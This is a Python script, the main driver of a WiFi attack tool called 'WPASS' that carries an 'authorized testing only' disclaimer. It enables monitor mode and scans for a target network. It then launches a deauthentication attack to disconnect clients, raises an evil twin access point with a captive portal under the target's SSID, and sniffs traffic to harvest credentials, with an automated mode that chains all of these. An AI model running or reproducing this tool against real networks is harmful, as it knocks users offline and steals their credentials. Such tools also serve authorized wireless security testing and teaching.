#!/usr/bin/env python3
"""
WPASS - WiFi Penetration Testing Automation Suite
Author: Educational Purpose Only
WARNING: Use only on authorized networks!
"""

import os
import sys
import time
import argparse
import subprocess
from colorama import init, Fore, Style

# Initialize colorama for colored output
init(autoreset=True)

# Import modules
try:
    from modules.scanner import WiFiScanner
    from modules.deauth import DeauthAttacker
    from modules.evil_twin import EvilTwinAP
    from modules.sniffer import PacketSniffer
    from modules.harvester import CredentialHarvester
except ImportError as e:
    print(f"{Fore.RED}[!] Error importing modules: {e}{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}[!] Make sure all modules are in the 'modules' directory{Style.RESET_ALL}")
    sys.exit(1)


class WPASS:
    def __init__(self):
        self.scanner = None
        self.deauther = None
        self.evil_twin = None
        self.sniffer = None
        self.harvester = None
        self.interface = None
        self.target_ssid = None
        self.target_bssid = None
        self.target_channel = None
        
    def print_banner(self):
        """Print WPASS banner"""
        banner = f"""
{Fore.CYAN}
╦ ╦╔═╗╔═╗╔═╗╔═╗
║║║╠═╝╠═╣╚═╗╚═╗
╚╩╝╩  ╩ ╩╚═╝╚═╝
{Style.RESET_ALL}
{Fore.YELLOW}WiFi Penetration Testing Automation Suite v1.0{Style.RESET_ALL}
{Fore.RED}⚠️  ONLY FOR AUTHORIZED TESTING - USE AT YOUR OWN RISK!{Style.RESET_ALL}
        """
        print(banner)
    
    def check_root(self):
        """Check if running as root"""
        if os.geteuid() != 0:
            print(f"{Fore.RED}[!] This tool must be run as root!{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[*] Try: sudo python3 {sys.argv[0]}{Style.RESET_ALL}")
            sys.exit(1)
    
    def check_dependencies(self):
        """Check if required dependencies are installed"""
        print(f"{Fore.CYAN}[*] Checking dependencies...{Style.RESET_ALL}")
        dependencies = ['airmon-ng', 'hostapd', 'dnsmasq']
        missing = []
        
        for dep in dependencies:
            try:
                subprocess.run(['which', dep], check=True, capture_output=True)
                print(f"{Fore.GREEN}[✓] {dep} found{Style.RESET_ALL}")
            except subprocess.CalledProcessError:
                missing.append(dep)
                print(f"{Fore.RED}[✗] {dep} not found{Style.RESET_ALL}")
        
        if missing:
            print(f"\n{Fore.RED}[!] Missing dependencies: {', '.join(missing)}{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[*] Install with: sudo apt install {' '.join(missing)}{Style.RESET_ALL}")
            return False
        
        print(f"{Fore.GREEN}[✓] All dependencies installed{Style.RESET_ALL}\n")
        return True
    
    def select_interface(self):
        """Select wireless interface"""
        print(f"{Fore.CYAN}[*] Detecting wireless interfaces...{Style.RESET_ALL}")
        try:
            result = subprocess.run(['iwconfig'], capture_output=True, text=True, stderr=subprocess.STDOUT)
            interfaces = []
            
            for line in result.stdout.split('\n'):
                if 'IEEE 802.11' in line or 'ESSID' in line:
                    interface = line.split()[0]
                    if interface and interface not in interfaces:
                        interfaces.append(interface)
            
            if not interfaces:
                print(f"{Fore.RED}[!] No wireless interfaces found!{Style.RESET_ALL}")
                return None
            
            print(f"\n{Fore.GREEN}Available interfaces:{Style.RESET_ALL}")
            for i, iface in enumerate(interfaces, 1):
                print(f"{Fore.YELLOW}[{i}] {iface}{Style.RESET_ALL}")
            
            choice = input(f"\n{Fore.CYAN}Select interface (1-{len(interfaces)}): {Style.RESET_ALL}")
            try:
                self.interface = interfaces[int(choice) - 1]
                print(f"{Fore.GREEN}[✓] Selected interface: {self.interface}{Style.RESET_ALL}\n")
                return self.interface
            except (ValueError, IndexError):
                print(f"{Fore.RED}[!] Invalid selection{Style.RESET_ALL}")
                return None
                
        except Exception as e:
            print(f"{Fore.RED}[!] Error detecting interfaces: {e}{Style.RESET_ALL}")
            return None
    
    def enable_monitor_mode(self):
        """Enable monitor mode on interface"""
        print(f"{Fore.CYAN}[*] Enabling monitor mode on {self.interface}...{Style.RESET_ALL}")
        try:
            # Kill interfering processes
            subprocess.run(['airmon-ng', 'check', 'kill'], capture_output=True)
            time.sleep(1)
            
            # Enable monitor mode
            result = subprocess.run(['airmon-ng', 'start', self.interface], 
                                  capture_output=True, text=True)
            
            # Update interface name (usually adds 'mon')
            if 'mon' not in self.interface:
                self.interface = self.interface + 'mon'
            
            print(f"{Fore.GREEN}[✓] Monitor mode enabled on {self.interface}{Style.RESET_ALL}\n")
            return True
        except Exception as e:
            print(f"{Fore.RED}[!] Error enabling monitor mode: {e}{Style.RESET_ALL}")
            return False
    
    def scan_networks(self):
        """Scan for WiFi networks"""
        print(f"{Fore.CYAN}[*] Scanning for WiFi networks...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Press Ctrl+C to stop scanning{Style.RESET_ALL}\n")
        
        self.scanner = WiFiScanner(self.interface)
        networks = self.scanner.scan(duration=30)
        
        if not networks:
            print(f"{Fore.RED}[!] No networks found{Style.RESET_ALL}")
            return False
        
        print(f"\n{Fore.GREEN}Found {len(networks)} networks:{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'ID':<4} {'SSID':<32} {'BSSID':<20} {'CH':<4} {'PWR':<5}{Style.RESET_ALL}")
        print("=" * 70)
        
        for i, net in enumerate(networks, 1):
            ssid = net.get('ssid', 'Hidden')
            bssid = net.get('bssid', 'Unknown')
            channel = net.get('channel', '?')
            power = net.get('power', '?')
            print(f"{i:<4} {ssid:<32} {bssid:<20} {channel:<4} {power:<5}")
        
        # Select target
        choice = input(f"\n{Fore.CYAN}Select target network (1-{len(networks)}): {Style.RESET_ALL}")
        try:
            target = networks[int(choice) - 1]
            self.target_ssid = target.get('ssid', 'Hidden')
            self.target_bssid = target.get('bssid')
            self.target_channel = target.get('channel')
            
            print(f"\n{Fore.GREEN}[✓] Target selected:{Style.RESET_ALL}")
            print(f"    SSID: {self.target_ssid}")
            print(f"    BSSID: {self.target_bssid}")
            print(f"    Channel: {self.target_channel}\n")
            return True
        except (ValueError, IndexError):
            print(f"{Fore.RED}[!] Invalid selection{Style.RESET_ALL}")
            return False
    
    def launch_deauth_attack(self):
        """Launch deauthentication attack"""
        print(f"{Fore.CYAN}[*] Launching deauthentication attack...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] This will disconnect clients from {self.target_ssid}{Style.RESET_ALL}")
        
        duration = input(f"{Fore.CYAN}Attack duration in seconds (default: 60): {Style.RESET_ALL}") or "60"
        
        self.deauther = DeauthAttacker(self.interface)
        self.deauther.attack(self.target_bssid, int(duration))
        
        print(f"{Fore.GREEN}[✓] Deauthentication attack completed{Style.RESET_ALL}\n")
    
    def launch_evil_twin(self):
        """Launch Evil Twin AP"""
        print(f"{Fore.CYAN}[*] Setting up Evil Twin AP...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Creating fake AP with SSID: {self.target_ssid}{Style.RESET_ALL}")
        
        self.evil_twin = EvilTwinAP(self.interface, self.target_ssid, self.target_channel)
        
        if self.evil_twin.setup():
            print(f"{Fore.GREEN}[✓] Evil Twin AP is running{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[*] Captive portal available at: http://192.168.1.1{Style.RESET_ALL}\n")
            return True
        else:
            print(f"{Fore.RED}[!] Failed to setup Evil Twin AP{Style.RESET_ALL}")
            return False
    
    def start_sniffing(self):
        """Start packet sniffing"""
        print(f"{Fore.CYAN}[*] Starting packet sniffer...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Press Ctrl+C to stop sniffing{Style.RESET_ALL}\n")
        
        self.sniffer = PacketSniffer(self.interface)
        self.harvester = CredentialHarvester()
        
        try:
            self.sniffer.start_sniffing(self.harvester.process_packet)
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Stopping packet sniffer...{Style.RESET_ALL}")
            self.sniffer.stop_sniffing()
        
        # Display captured credentials
        self.harvester.display_credentials()
    
    def automated_attack(self):
        """Run automated attack sequence"""
        print(f"{Fore.CYAN}[*] Starting automated attack sequence...{Style.RESET_ALL}\n")
        
        # Step 1: Scan networks
        if not self.scan_networks():
            return
        
        input(f"{Fore.YELLOW}[*] Press Enter to continue with deauth attack...{Style.RESET_ALL}")
        
        # Step 2: Deauth attack
        self.launch_deauth_attack()
        
        input(f"{Fore.YELLOW}[*] Press Enter to launch Evil Twin AP...{Style.RESET_ALL}")
        
        # Step 3: Launch Evil Twin
        if not self.launch_evil_twin():
            return
        
        # Step 4: Start sniffing
        print(f"{Fore.CYAN}[*] Starting credential harvesting...{Style.RESET_ALL}")
        self.start_sniffing()
    
    def manual_mode(self):
        """Run in manual mode with menu"""
        while True:
            print(f"\n{Fore.CYAN}=== WPASS Manual Mode ==={Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[1] Scan WiFi Networks{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[2] Launch Deauth Attack{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[3] Launch Evil Twin AP{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[4] Start Packet Sniffing{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[5] View Captured Credentials{Style.RESET_ALL}")
            print(f"{Fore.RED}[0] Exit{Style.RESET_ALL}")
            
            choice = input(f"\n{Fore.CYAN}Select option: {Style.RESET_ALL}")
            
            if choice == '1':
                self.scan_networks()
            elif choice == '2':
                if not self.target_bssid:
                    print(f"{Fore.RED}[!] Please scan networks first{Style.RESET_ALL}")
                else:
                    self.launch_deauth_attack()
            elif choice == '3':
                if not self.target_ssid:
                    print(f"{Fore.RED}[!] Please scan networks first{Style.RESET_ALL}")
                else:
                    self.launch_evil_twin()
            elif choice == '4':
                self.start_sniffing()
            elif choice == '5':
                if self.harvester:
                    self.harvester.display_credentials()
                else:
                    print(f"{Fore.YELLOW}[!] No credentials captured yet{Style.RESET_ALL}")
            elif choice == '0':
                print(f"{Fore.YELLOW}[*] Exiting...{Style.RESET_ALL}")
                break
            else:
                print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")
    
    def cleanup(self):
        """Cleanup and restore normal mode"""
        print(f"\n{Fore.CYAN}[*] Cleaning up...{Style.RESET_ALL}")
        
        try:
            if self.evil_twin:
                self.evil_twin.stop()
            
            if self.interface and 'mon' in self.interface:
                base_interface = self.interface.replace('mon', '')
                subprocess.run(['airmon-ng', 'stop', self.interface], capture_output=True)
                print(f"{Fore.GREEN}[✓] Monitor mode disabled{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[!] Cleanup error: {e}{Style.RESET_ALL}")
        
        print(f"{Fore.GREEN}[✓] Cleanup completed{Style.RESET_ALL}")


def main():
    parser = argparse.ArgumentParser(description='WPASS - WiFi Penetration Testing Suite')
    parser.add_argument('--auto', action='store_true', help='Run automated attack sequence')
    parser.add_argument('--manual', action='store_true', help='Run in manual mode')
    parser.add_argument('--scan-only', action='store_true', help='Only scan networks')
    args = parser.parse_args()
    
    wpass = WPASS()
    
    try:
        wpass.print_banner()
        wpass.check_root()
        
        if not wpass.check_dependencies():
            sys.exit(1)
        
        if not wpass.select_interface():
            sys.exit(1)
        
        if not wpass.enable_monitor_mode():
            sys.exit(1)
        
        if args.scan_only:
            wpass.scan_networks()
        elif args.auto:
            wpass.automated_attack()
        else:
            wpass.manual_mode()
            
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[*] Interrupted by user{Style.RESET_ALL}")
    except Exception as e:
        print(f"{Fore.RED}[!] Error: {e}{Style.RESET_ALL}")
    finally:
        wpass.cleanup()


if __name__ == '__main__':
    main()
